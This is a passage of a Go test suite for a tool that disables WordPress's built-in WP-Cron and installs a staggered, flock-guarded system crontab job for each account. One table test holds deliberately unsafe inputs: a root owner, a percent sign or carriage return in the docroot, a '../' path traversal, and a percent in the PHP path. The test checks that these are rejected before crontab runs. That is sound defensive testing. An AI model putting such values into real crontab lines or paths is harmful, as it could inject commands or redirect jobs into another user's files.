package checks

import (
	"cmp"
	"context"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"
)

const sampleWPConfig = `<?php
define( 'DB_NAME', 'alice_wp' );
define( 'DB_USER', 'alice_wp' );
$table_prefix = 'wp_';

/* That's all, stop editing! Happy publishing. */

if ( ! defined( 'ABSPATH' ) ) {
	define( 'ABSPATH', __DIR__ . '/' );
}
require_once ABSPATH . 'wp-settings.php';
`

// withWPCronOwner injects a deterministic owner so the fix does not depend on
// which OS user runs `go test` (and so the root-owner guard never trips here).
func withWPCronOwner(t *testing.T, name string) {
	t.Helper()
	prev := wpCronOwnerName
	wpCronOwnerName = func(os.FileInfo) (string, error) { return name, nil }
	t.Cleanup(func() { wpCronOwnerName = prev })
}

// wpCronTestEnv builds an account web root with a wp-config.php under a
// t.TempDir() and points fixPerfAllowedRoots at it. Returns the config path
// and its parent docroot.
func wpCronTestEnv(t *testing.T, content string) (cfgPath, docroot string) {
	t.Helper()
	withWPCronOwner(t, "alice")
	root := realTempDir(t)
	withPerfFixRoots(t, root)
	docroot = filepath.Join(root, "alice", "public_html")
	if err := os.MkdirAll(docroot, 0o755); err != nil {
		t.Fatal(err)
	}
	cfgPath = filepath.Join(docroot, "wp-config.php")
	if err := os.WriteFile(cfgPath, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"wp-settings.php", "wp-cron.php", "wp-load.php"} {
		if err := os.WriteFile(filepath.Join(docroot, name), []byte("<?php\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for _, name := range []string{"wp-admin", "wp-includes"} {
		if err := os.Mkdir(filepath.Join(docroot, name), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	return cfgPath, docroot
}

// crontabRecorder is a mockCmd that emulates `crontab -u <user> -l` returning
// a fixed body and captures the content written by `crontab -u <user> <file>`.
type crontabRecorder struct {
	existing      string
	installCalls  int
	lastInstalled string
}

func (c *crontabRecorder) mock() *mockCmd {
	return &mockCmd{
		runContextStdout: func(_ context.Context, name string, args ...string) ([]byte, error) {
			if name == "crontab" && containsArg(args, "-l") {
				return []byte(c.existing), nil
			}
			return nil, nil
		},
		run: func(name string, args ...string) ([]byte, error) {
			if name == "crontab" && !containsArg(args, "-l") && len(args) > 0 {
				c.installCalls++
				// Install form is `crontab -u <user> <file>`; the last arg is
				// the spool file we wrote. Read it before the caller removes it.
				if b, err := os.ReadFile(args[len(args)-1]); err == nil {
					c.lastInstalled = string(b)
				}
			}
			return nil, nil
		},
	}
}

func containsArg(args []string, want string) bool {
	for _, a := range args {
		if a == want {
			return true
		}
	}
	return false
}

func TestFixDisableWPCronInsertsDefineAndInstallsCron(t *testing.T) {
	cfgPath, docroot := wpCronTestEnv(t, sampleWPConfig)
	rec := &crontabRecorder{existing: ""}
	withMockCmd(t, rec.mock())

	res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if !res.Success {
		t.Fatalf("expected success, got %+v", res)
	}

	out, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	body := string(out)
	if strings.Count(body, "DISABLE_WP_CRON") != 1 {
		t.Fatalf("expected exactly one DISABLE_WP_CRON define, got:\n%s", body)
	}
	if !strings.Contains(body, "define( 'DISABLE_WP_CRON', true )") {
		t.Errorf("define not written in expected form:\n%s", body)
	}
	// Insertion must land before the require of wp-settings.php so the
	// constant is defined before WordPress reads it.
	if di, ri := strings.Index(body, "DISABLE_WP_CRON"), strings.Index(body, "wp-settings.php"); di < 0 || ri < 0 || di > ri {
		t.Errorf("define must appear before wp-settings.php require (define=%d require=%d)", di, ri)
	}

	if rec.installCalls != 1 {
		t.Fatalf("expected exactly one crontab install, got %d", rec.installCalls)
	}
	cron := rec.lastInstalled
	m := regexp.MustCompile(`(?m)^(\d+)-59/5 \* \* \* \* `).FindStringSubmatch(cron)
	if m == nil {
		t.Fatalf("cron schedule not a staggered 5-minute field:\n%s", cron)
	}
	if off, _ := strconv.Atoi(m[1]); off < 0 || off >= 5 {
		t.Errorf("stagger offset %d outside [0,5):\n%s", off, cron)
	}
	if !strings.Contains(cron, "cd "+shellQuote(docroot)+" &&") {
		t.Errorf("cron missing docroot %q:\n%s", docroot, cron)
	}
	if !strings.Contains(cron, `flock -n "$HOME/.csm-wpcron-`) {
		t.Errorf("cron missing flock overlap guard:\n%s", cron)
	}
	if !strings.Contains(cron, "wp-cron.php") || !strings.Contains(cron, "/usr/local/bin/php") {
		t.Errorf("cron missing php/wp-cron invocation:\n%s", cron)
	}
}

func TestWPCronJobLineStaggersDeterministically(t *testing.T) {
	opts := WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"}
	first := wpCronJobLine("alice", "/home/alice/public_html", opts)
	second := wpCronJobLine("alice", "/home/alice/public_html", opts)
	if first != second {
		t.Fatalf("job line must be deterministic:\n%s\n%s", first, second)
	}

	re := regexp.MustCompile(`^(\d+)-59/15 \* \* \* \* `)
	offsets := map[string]bool{}
	for i := 0; i < 40; i++ {
		owner := fmt.Sprintf("acct%02d", i)
		line := wpCronJobLine(owner, "/home/"+owner+"/public_html", opts)
		m := re.FindStringSubmatch(line)
		if m == nil {
			t.Fatalf("job line for %s not staggered:\n%s", owner, line)
		}
		if off, _ := strconv.Atoi(m[1]); off < 0 || off >= 15 {
			t.Fatalf("offset %d for %s outside [0,15)", off, owner)
		}
		offsets[m[1]] = true
	}
	// 40 accounts hashed into 15 slots: a broken (constant) hash would land
	// on one slot; require real spread.
	if len(offsets) < 5 {
		t.Errorf("expected at least 5 distinct stagger offsets across 40 accounts, got %d", len(offsets))
	}
}

func TestWPCronJobLineLocksPerDocroot(t *testing.T) {
	opts := WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"}
	lockRe := regexp.MustCompile(`flock -n "\$HOME/\.csm-wpcron-([0-9a-f]{8})\.lock"`)

	a := wpCronJobLine("alice", "/home/alice/public_html", opts)
	b := wpCronJobLine("alice", "/home/alice/public_html/shop.example.com", opts)
	ma, mb := lockRe.FindStringSubmatch(a), lockRe.FindStringSubmatch(b)
	if ma == nil || mb == nil {
		t.Fatalf("job lines missing per-docroot lock:\n%s\n%s", a, b)
	}
	if ma[1] == mb[1] {
		t.Errorf("two docroots of one account must not share a lock file: %s", ma[1])
	}
	// flock must wrap the php invocation, after the cd.
	if cd, fl, php := strings.Index(a, "cd "), strings.Index(a, "flock "), strings.Index(a, "wp-cron.php"); cd >= fl || fl >= php {
		t.Errorf("expected cd ... && flock ... php ... wp-cron.php ordering:\n%s", a)
	}
}

func TestWPCronJobLineContainsNoCronPercent(t *testing.T) {
	line := wpCronJobLine("alice", "/home/alice/public_html", WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"})
	if strings.Contains(line, "%") {
		t.Fatalf("cron command must not contain a literal percent:\n%s", line)
	}
}

func TestWPCronJobLineEveryMinuteInterval(t *testing.T) {
	opts := WPCronFixOptions{IntervalMinutes: 1, PHPBin: "/usr/local/bin/php"}
	line := wpCronJobLine("alice", "/home/alice/public_html", opts)
	if !strings.HasPrefix(line, "* * * * * ") {
		t.Errorf("interval 1 must emit a plain every-minute schedule:\n%s", line)
	}
}

func TestWPCronMinuteFieldKeepsNonDivisorIntervalBound(t *testing.T) {
	field := wpCronMinuteField(16, 17)
	if field != "7,16,33,50" {
		t.Fatalf("wpCronMinuteField(16, 17) = %q, want shifted minute list", field)
	}

	var minutes []int
	for _, part := range strings.Split(field, ",") {
		minute, err := strconv.Atoi(part)
		if err != nil {
			t.Fatalf("invalid minute %q in %q", part, field)
		}
		minutes = append(minutes, minute)
	}
	for i := range minutes {
		next := minutes[(i+1)%len(minutes)]
		if i == len(minutes)-1 {
			next += 60
		}
		if gap := next - minutes[i]; gap > 17 {
			t.Fatalf("minute field %q has gap %d, want <= 17", field, gap)
		}
	}
}

func TestInstallUserWPCronUpgradesLegacyManagedLine(t *testing.T) {
	docroot := "/home/alice/public_html"
	otherDocroot := "/home/alice/public_html/blog.example.com"
	opts := WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"}
	currentOther := wpCronJobLine("alice", otherDocroot, opts)
	legacy := "MAILTO=ops@example.com\n" +
		"0 3 * * * /usr/bin/backup-home\n" +
		"# CSM WP-Cron " + docroot + "\n" +
		"*/5 * * * * cd '" + docroot + "' && '/usr/local/bin/php' -d max_execution_time=300 wp-cron.php >/dev/null 2>&1\n" +
		"# CSM WP-Cron " + otherDocroot + "\n" +
		currentOther + "\n"
	rec := &crontabRecorder{existing: legacy}
	withMockCmd(t, rec.mock())

	installed, err := installUserWPCron("alice", docroot, opts)
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if !installed {
		t.Fatal("legacy managed line must be upgraded, not left in place")
	}
	if rec.installCalls != 1 {
		t.Fatalf("expected one crontab install, got %d", rec.installCalls)
	}

	got := rec.lastInstalled
	want := wpCronJobLine("alice", docroot, opts)
	if !strings.Contains(got, "# CSM WP-Cron "+docroot+"\n"+want+"\n") {
		t.Errorf("upgraded crontab missing marker + new job line:\n%s", got)
	}
	if strings.Contains(got, "*/5 * * * *") {
		t.Errorf("legacy schedule must be replaced:\n%s", got)
	}
	if !strings.Contains(got, "MAILTO=ops@example.com") || !strings.Contains(got, "0 3 * * * /usr/bin/backup-home") {
		t.Errorf("unrelated crontab lines must survive the upgrade:\n%s", got)
	}
	if !strings.Contains(got, "# CSM WP-Cron "+otherDocroot+"\n"+currentOther+"\n") {
		t.Errorf("managed line for the other docroot must stay untouched:\n%s", got)
	}
	if c := strings.Count(got, "# CSM WP-Cron "+docroot+"\n"); c != 1 {
		t.Errorf("expected exactly one marker for %s, got %d:\n%s", docroot, c, got)
	}
}

func TestInstallUserWPCronRepairsDanglingManagedMarker(t *testing.T) {
	docroot := "/home/alice/public_html"
	opts := WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"}
	existing := "MAILTO=ops@example.com\n# CSM WP-Cron " + docroot
	rec := &crontabRecorder{existing: existing}
	withMockCmd(t, rec.mock())

	installed, err := installUserWPCron("alice", docroot, opts)
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if !installed {
		t.Fatal("dangling managed marker must be repaired")
	}

	want := "# CSM WP-Cron " + docroot + "\n" + wpCronJobLine("alice", docroot, opts) + "\n"
	if !strings.Contains(rec.lastInstalled, want) {
		t.Fatalf("dangling marker was not repaired in place:\n%s", rec.lastInstalled)
	}
	if c := strings.Count(rec.lastInstalled, "# CSM WP-Cron "+docroot); c != 1 {
		t.Fatalf("dangling marker repair must not duplicate markers, got %d:\n%s", c, rec.lastInstalled)
	}
	if !strings.Contains(rec.lastInstalled, "MAILTO=ops@example.com\n") {
		t.Fatalf("unrelated crontab data must survive dangling marker repair:\n%s", rec.lastInstalled)
	}
}

func TestInstallUserWPCronLeavesUnmanagedWPCronAlone(t *testing.T) {
	docroot := "/home/alice/public_html"
	existing := "*/10 * * * * cd '" + docroot + "' && /usr/local/bin/php wp-cron.php >/dev/null 2>&1\n"
	rec := &crontabRecorder{existing: existing}
	withMockCmd(t, rec.mock())

	installed, err := installUserWPCron("alice", docroot, WPCronFixOptions{IntervalMinutes: 15, PHPBin: "/usr/local/bin/php"})
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if installed || rec.installCalls != 0 {
		t.Errorf("customer-authored wp-cron line must not be rewritten (installed=%v calls=%d)", installed, rec.installCalls)
	}
}

func TestInstallUserWPCronRejectsUnsafeInputsBeforeCrontab(t *testing.T) {
	cases := []struct {
		name    string
		owner   string
		docroot string
		phpBin  string
	}{
		{name: "root owner", owner: "root", docroot: "/home/alice/public_html", phpBin: "/usr/local/bin/php"},
		{name: "invalid owner", owner: "_alice", docroot: "/home/alice/public_html", phpBin: "/usr/local/bin/php"},
		{name: "percent docroot", owner: "alice", docroot: "/home/alice/public%html", phpBin: "/usr/local/bin/php"},
		{name: "control docroot", owner: "alice", docroot: "/home/alice/public\rhtml", phpBin: "/usr/local/bin/php"},
		{name: "unclean docroot", owner: "alice", docroot: "/home/alice/../bob/public_html", phpBin: "/usr/local/bin/php"},
		{name: "percent php", owner: "alice", docroot: "/home/alice/public_html", phpBin: "/usr/local/bin/php%bad"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			called := false
			withMockCmd(t, &mockCmd{
				runContextStdout: func(context.Context, string, ...string) ([]byte, error) {
					called = true
					return nil, nil
				},
				run: func(string, ...string) ([]byte, error) {
					called = true
					return nil, nil
				},
			})

			installed, err := installUserWPCron(tc.owner, tc.docroot, WPCronFixOptions{IntervalMinutes: 15, PHPBin: tc.phpBin})
			if err == nil {
				t.Fatal("expected unsafe input to be rejected")
			}
			if installed {
				t.Fatal("unsafe input must not report an install")
			}
			if called {
				t.Fatal("unsafe input must be rejected before invoking crontab")
			}
		})
	}
}

func TestFixDisableWPCronSerializesConfigWrites(t *testing.T) {
	cfgPath, _ := wpCronTestEnv(t, sampleWPConfig)

	prevOwner := wpCronOwnerName
	var ownerMu sync.Mutex
	ownerCalls := 0
	ownerSecondSeen := make(chan struct{})
	var closeOwnerSecond sync.Once
	wpCronOwnerName = func(os.FileInfo) (string, error) {
		ownerMu.Lock()
		ownerCalls++
		call := ownerCalls
		if call == 2 {
			closeOwnerSecond.Do(func() { close(ownerSecondSeen) })
		}
		ownerMu.Unlock()

		if call == 1 {
			select {
			case <-ownerSecondSeen:
			case <-time.After(200 * time.Millisecond):
			}
		}
		return "alice", nil
	}
	t.Cleanup(func() { wpCronOwnerName = prevOwner })

	var cronMu sync.Mutex
	crontab := ""
	installCalls := 0
	withMockCmd(t, &mockCmd{
		runContextStdout: func(_ context.Context, name string, args ...string) ([]byte, error) {
			if name == "crontab" && containsArg(args, "-l") {
				cronMu.Lock()
				defer cronMu.Unlock()
				return []byte(crontab), nil
			}
			return nil, nil
		},
		run: func(name string, args ...string) ([]byte, error) {
			if name == "crontab" && !containsArg(args, "-l") && len(args) > 0 {
				b, err := os.ReadFile(args[len(args)-1])
				if err != nil {
					return nil, err
				}
				cronMu.Lock()
				crontab = string(b)
				installCalls++
				cronMu.Unlock()
			}
			return nil, nil
		},
	})

	start := make(chan struct{})
	results := make(chan RemediationResult, 2)
	for range 2 {
		go func() {
			<-start
			results <- FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
		}()
	}
	close(start)

	var got []RemediationResult
	for range 2 {
		select {
		case res := <-results:
			if !res.Success {
				t.Fatalf("concurrent WP-Cron fix should be idempotent, got %+v", res)
			}
			got = append(got, res)
		case <-time.After(2 * time.Second):
			t.Fatal("timed out waiting for concurrent WP-Cron fixes")
		}
	}

	body, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Count(string(body), "DISABLE_WP_CRON") != 1 {
		t.Fatalf("expected one DISABLE_WP_CRON define after concurrent fixes, got:\n%s", string(body))
	}
	if installCalls != 1 {
		t.Fatalf("expected one crontab install after concurrent fixes, got %d", installCalls)
	}

	noChange := 0
	for _, res := range got {
		if strings.Contains(res.Description, "already disabled and system cron already present") {
			noChange++
		}
	}
	if noChange != 1 {
		t.Fatalf("expected one concurrent caller to observe the completed fix, got results: %+v", got)
	}
}

func TestFixDisableWPCronIdempotent(t *testing.T) {
	already := strings.Replace(sampleWPConfig,
		"$table_prefix = 'wp_';",
		"$table_prefix = 'wp_';\ndefine( 'DISABLE_WP_CRON', true );", 1)
	cfgPath, docroot := wpCronTestEnv(t, already)
	// Existing crontab already carries our managed line for this docroot in
	// the current format.
	opts := WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"}
	rec := &crontabRecorder{existing: "# CSM WP-Cron " + docroot + "\n" + wpCronJobLine("alice", docroot, opts) + "\n"}
	withMockCmd(t, rec.mock())

	before, _ := os.ReadFile(cfgPath)
	res := FixDisableWPCron(cfgPath, opts)
	if !res.Success {
		t.Fatalf("expected success on no-op, got %+v", res)
	}
	after, _ := os.ReadFile(cfgPath)
	if string(before) != string(after) {
		t.Errorf("wp-config.php must be untouched when already disabled")
	}
	if strings.Count(string(after), "DISABLE_WP_CRON") != 1 {
		t.Errorf("must not duplicate the define")
	}
	if rec.installCalls != 0 {
		t.Errorf("must not rewrite crontab when managed line already present, got %d installs", rec.installCalls)
	}
}

func TestFixDisableWPCronInstallsCronWhenDefinePresentButCronMissing(t *testing.T) {
	already := strings.Replace(sampleWPConfig,
		"$table_prefix = 'wp_';",
		"$table_prefix = 'wp_';\ndefine( 'DISABLE_WP_CRON', true );", 1)
	cfgPath, _ := wpCronTestEnv(t, already)
	rec := &crontabRecorder{existing: ""} // no managed line yet
	withMockCmd(t, rec.mock())

	res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if !res.Success {
		t.Fatalf("expected success, got %+v", res)
	}
	if rec.installCalls != 1 {
		t.Errorf("expected cron install when define present but cron absent, got %d", rec.installCalls)
	}
}

func TestFixDisableWPCronOwnerLookupFailureLeavesFileUntouched(t *testing.T) {
	cfgPath, _ := wpCronTestEnv(t, sampleWPConfig)
	prev := wpCronOwnerName
	wpCronOwnerName = func(os.FileInfo) (string, error) { return "", fmt.Errorf("owner lookup failed") }
	t.Cleanup(func() { wpCronOwnerName = prev })
	rec := &crontabRecorder{}
	withMockCmd(t, rec.mock())

	before, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if res.Success {
		t.Fatalf("expected owner lookup failure")
	}
	after, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(after) != string(before) {
		t.Errorf("wp-config.php must stay unchanged when owner lookup fails")
	}
	if rec.installCalls != 0 {
		t.Errorf("must not install cron when owner lookup fails, got %d installs", rec.installCalls)
	}
}

func TestFixDisableWPCronIgnoresCommentedDisableDefine(t *testing.T) {
	commented := strings.Replace(sampleWPConfig,
		"$table_prefix = 'wp_';",
		"$table_prefix = 'wp_';\n// define( 'DISABLE_WP_CRON', true );", 1)
	cfgPath, _ := wpCronTestEnv(t, commented)
	rec := &crontabRecorder{existing: ""}
	withMockCmd(t, rec.mock())

	res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if !res.Success {
		t.Fatalf("expected success, got %+v", res)
	}
	body, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(body), wpCronEditMarker) {
		t.Fatalf("expected active remediation define, got:\n%s", string(body))
	}
	if !wpCronHasActiveDisableDefine(body) {
		t.Fatalf("expected an active DISABLE_WP_CRON define, got:\n%s", string(body))
	}
	if rec.installCalls != 1 {
		t.Errorf("expected cron install, got %d", rec.installCalls)
	}
}

func TestFixDisableWPCronRejectsNonConfigFile(t *testing.T) {
	root := realTempDir(t)
	withPerfFixRoots(t, root)
	docroot := filepath.Join(root, "alice", "public_html")
	if err := os.MkdirAll(docroot, 0o755); err != nil {
		t.Fatal(err)
	}
	other := filepath.Join(docroot, "settings.php")
	if err := os.WriteFile(other, []byte("<?php\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	rec := &crontabRecorder{}
	withMockCmd(t, rec.mock())

	res := FixDisableWPCron(other, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if res.Success {
		t.Fatalf("expected refusal for non wp-config.php file")
	}
	if rec.installCalls != 0 {
		t.Errorf("must not touch crontab on refusal")
	}
}

func TestFixDisableWPCronRefusesWithoutInsertionPoint(t *testing.T) {
	for _, tc := range []struct{ bad, want string }{
		// No "stop editing" marker and no wp-settings require: refuse rather
		// than corrupt an unfamiliar PHP file.
		{"<?php\ndefine( 'DB_NAME', 'x' );\n// nothing else\n", "not a complete WordPress install"},
		// The line of the require starts inside a comment.
		{"<?php\n$table_prefix = 'wp_';\n/* load\n*/ require_once ABSPATH . 'wp-settings.php';\n", "safe insertion point"},
	} {
		cfgPath, _ := wpCronTestEnv(t, tc.bad)
		rec := &crontabRecorder{}
		withMockCmd(t, rec.mock())

		res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
		if res.Success || !res.Refused || !strings.Contains(res.Error, tc.want) {
			t.Fatalf("result %+v, want a refusal with %q", res, tc.want)
		}
		out, _ := os.ReadFile(cfgPath)
		if string(out) != tc.bad {
			t.Errorf("file must be unchanged on refusal")
		}
		if rec.installCalls != 0 {
			t.Errorf("must not install cron on refusal")
		}
	}
}

func TestFixDisableWPCronRefusesOrphanedConfig(t *testing.T) {
	root := realTempDir(t)
	withPerfFixRoots(t, root)
	docroot := filepath.Join(root, "alice", "public_html")
	if err := os.MkdirAll(docroot, 0o755); err != nil {
		t.Fatal(err)
	}
	configPath := filepath.Join(docroot, "wp-config.php")
	if err := os.WriteFile(configPath, []byte(sampleWPConfig), 0o644); err != nil {
		t.Fatal(err)
	}
	rec := &crontabRecorder{}
	withMockCmd(t, rec.mock())

	before, err := os.ReadFile(configPath)
	if err != nil {
		t.Fatal(err)
	}
	res := FixDisableWPCron(configPath, WPCronFixOptions{PHPBin: "/usr/local/bin/php"})
	if res.Success {
		t.Fatalf("orphaned wp-config.php was remediated: %+v", res)
	}
	after, err := os.ReadFile(configPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(after) != string(before) || rec.installCalls != 0 {
		t.Fatalf("orphaned config changed: installs=%d body=%s", rec.installCalls, after)
	}
}

func TestFixDisableWPCronInsertsBeforeRequireWhenNoMarker(t *testing.T) {
	noMarker := "<?php\ndefine( 'DB_NAME', 'x' );\n$table_prefix = 'wp_';\nrequire_once ABSPATH . 'wp-settings.php';\n"
	cfgPath, _ := wpCronTestEnv(t, noMarker)
	rec := &crontabRecorder{}
	withMockCmd(t, rec.mock())

	res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if !res.Success {
		t.Fatalf("expected success using wp-settings fallback, got %+v", res)
	}
	body, _ := os.ReadFile(cfgPath)
	di, ri := strings.Index(string(body), "DISABLE_WP_CRON"), strings.Index(string(body), "wp-settings.php")
	if di < 0 || ri < 0 || di > ri {
		t.Errorf("define must precede wp-settings require")
	}
}

func TestInsertDisableWPCronSkipsMarkerInsideBlockComment(t *testing.T) {
	inComment := "<?php\n/*\nThat's all, stop editing!\n*/\nrequire_once ABSPATH . 'wp-settings.php';\n"
	out, ok := insertDisableWPCron([]byte(inComment))
	if !ok {
		t.Fatalf("expected fallback to active wp-settings.php require")
	}
	body := string(out)
	defineIdx := strings.Index(body, "DISABLE_WP_CRON")
	commentEndIdx := strings.Index(body, "*/")
	requireIdx := strings.Index(body, "wp-settings.php")
	if defineIdx < 0 || commentEndIdx < 0 || requireIdx < 0 {
		t.Fatalf("missing expected text after rewrite:\n%s", body)
	}
	if defineIdx < commentEndIdx || defineIdx > requireIdx {
		t.Fatalf("define must land after the block comment and before require:\n%s", body)
	}
}

func TestInsertDisableWPCronRefusesHeredocOnlyInsertionPoint(t *testing.T) {
	inHeredoc := "<?php\n$banner = <<<TXT\nrequire_once ABSPATH . 'wp-settings.php';\nThat's all, stop editing!\nTXT;\n"
	if out, ok := insertDisableWPCron([]byte(inHeredoc)); ok {
		t.Fatalf("expected refusal for insertion points inside heredoc, got:\n%s", string(out))
	}
}

func TestWPCronIntervalClamping(t *testing.T) {
	cases := []struct {
		in   int
		want string // regexp over the minute field
	}{
		{0, `\d+-59/15`}, // non-positive falls back to the 15-minute default
		{-3, `\d+-59/15`},
		{5, `\d+-59/5`},
		{90, `\d+`}, // clamped to 60: a single staggered minute per hour
	}
	for _, tc := range cases {
		cfgPath, docroot := wpCronTestEnv(t, sampleWPConfig)
		rec := &crontabRecorder{}
		withMockCmd(t, rec.mock())
		res := FixDisableWPCron(cfgPath, WPCronFixOptions{IntervalMinutes: tc.in, PHPBin: "/usr/local/bin/php"})
		if !res.Success {
			t.Fatalf("interval %d: expected success, got %+v", tc.in, res)
		}
		re := regexp.MustCompile(`(?m)^` + tc.want + ` \* \* \* \* cd ` + regexp.QuoteMeta(shellQuote(docroot)))
		if !re.MatchString(rec.lastInstalled) {
			t.Errorf("interval %d: want minute field %q, cron:\n%s", tc.in, tc.want, rec.lastInstalled)
		}
	}
}

func TestCrontabHasWPCronJobRecognizesExistingForms(t *testing.T) {
	docroot := "/home/alice/public_html"
	cases := []struct {
		name    string
		line    string
		present bool
	}{
		{
			name:    "absolute path",
			line:    "*/10 * * * * /usr/local/bin/php " + filepath.Join(docroot, "wp-cron.php") + " >/dev/null 2>&1",
			present: true,
		},
		{
			name:    "quoted cd",
			line:    "*/10 * * * * cd " + shellQuote(docroot) + " && /usr/local/bin/php wp-cron.php >/dev/null 2>&1",
			present: true,
		},
		{
			name:    "other docroot prefix",
			line:    "*/10 * * * * cd " + shellQuote(docroot+"2") + " && /usr/local/bin/php wp-cron.php >/dev/null 2>&1",
			present: false,
		},
		{
			name:    "comment",
			line:    "# */10 * * * * cd " + shellQuote(docroot) + " && /usr/local/bin/php wp-cron.php",
			present: false,
		},
		{
			name:    "cron stdin after percent",
			line:    "*/10 * * * * cd " + shellQuote(docroot) + " % /usr/local/bin/php wp-cron.php",
			present: false,
		},
		{
			name:    "escaped percent before command",
			line:    `*/10 * * * * cd ` + shellQuote(docroot) + ` && printf '\%' && /usr/local/bin/php wp-cron.php`,
			present: true,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := crontabHasWPCronJob(tc.line+"\n", docroot); got != tc.present {
				t.Fatalf("crontabHasWPCronJob() = %v, want %v", got, tc.present)
			}
		})
	}
}

func TestInstallUserWPCronSerializesPerUserCrontabWrites(t *testing.T) {
	docrootA := "/home/alice/public_html"
	docrootB := "/home/alice/blog"
	var mu sync.Mutex
	crontab := ""
	readCalls := 0
	firstReadStarted := make(chan struct{})
	secondReadStarted := make(chan struct{})
	releaseFirst := make(chan struct{})

	withMockCmd(t, &mockCmd{
		runContextStdout: func(_ context.Context, name string, args ...string) ([]byte, error) {
			if name != "crontab" || !containsArg(args, "-l") {
				return nil, nil
			}
			mu.Lock()
			readCalls++
			call := readCalls
			current := crontab
			mu.Unlock()
			switch call {
			case 1:
				close(firstReadStarted)
				<-releaseFirst
			case 2:
				close(secondReadStarted)
			}
			return []byte(current), nil
		},
		run: func(name string, args ...string) ([]byte, error) {
			if name == "crontab" && !containsArg(args, "-l") && len(args) > 0 {
				b, err := os.ReadFile(args[len(args)-1])
				if err != nil {
					return nil, err
				}
				mu.Lock()
				crontab = string(b)
				mu.Unlock()
			}
			return nil, nil
		},
	})

	firstDone := make(chan error, 1)
	go func() {
		_, err := installUserWPCron("alice", docrootA, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
		firstDone <- err
	}()
	select {
	case <-firstReadStarted:
	case <-time.After(time.Second):
		t.Fatal("first crontab read did not start")
	}

	secondCalling := make(chan struct{})
	secondDone := make(chan error, 1)
	go func() {
		close(secondCalling)
		_, err := installUserWPCron("alice", docrootB, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
		secondDone <- err
	}()
	<-secondCalling

	secondReadBeforeRelease := false
	select {
	case <-secondReadStarted:
		secondReadBeforeRelease = true
	case <-time.After(100 * time.Millisecond):
	}
	close(releaseFirst)

	if err := <-firstDone; err != nil {
		t.Fatalf("first install: %v", err)
	}
	if err := <-secondDone; err != nil {
		t.Fatalf("second install: %v", err)
	}
	if secondReadBeforeRelease {
		t.Fatal("second crontab read started before the first install completed")
	}

	mu.Lock()
	final := crontab
	mu.Unlock()
	if !strings.Contains(final, docrootA) || !strings.Contains(final, docrootB) {
		t.Fatalf("final crontab must contain both installs, got:\n%s", final)
	}
}

func TestInstallUserWPCronSuppressesRealtimeEventDuringInstall(t *testing.T) {
	resetSelfWrites(t)
	docroot := "/home/alice/public_html"
	path := "/var/spool/cron/alice"
	var spool []byte
	withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
		if name == path && spool != nil {
			return append([]byte(nil), spool...), nil
		}
		return nil, os.ErrNotExist
	}})
	withMockCmd(t, &mockCmd{
		runContextStdout: func(context.Context, string, ...string) ([]byte, error) { return nil, nil },
		run: func(name string, args ...string) ([]byte, error) {
			if name != "crontab" || containsArg(args, "-l") {
				return nil, nil
			}
			data, err := os.ReadFile(args[len(args)-1])
			if err != nil {
				return nil, err
			}
			spool = append([]byte(nil), data...)
			if _, emit := EvaluateSensitiveFileWrite(path, 0, 1234, "crontab"); emit {
				t.Error("realtime crontab write must be suppressed while install is still returning")
			}
			return nil, nil
		},
	})

	installed, err := installUserWPCron("alice", docroot, WPCronFixOptions{IntervalMinutes: 5, PHPBin: "/usr/local/bin/php"})
	if err != nil {
		t.Fatalf("installUserWPCron: %v", err)
	}
	if !installed {
		t.Fatal("expected crontab install")
	}
}

func TestInstallUserWPCronRecordsOnDiskSpoolContent(t *testing.T) {
	resetSelfWrites(t)
	docroot := "/home/alice/public_html"
	path := "/var/spool/cron/alice"
	var staged []byte
	var spool []byte
	withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
		if name == path && spool != nil {
			return append([]byte(nil), spool...), nil
		}
		return nil, os.ErrNotExist
	}})
	withMockCmd(t, &mockCmd{
		runContextStdout: func(context.Context, string, ...string) ([]byte, error) { return nil, nil },
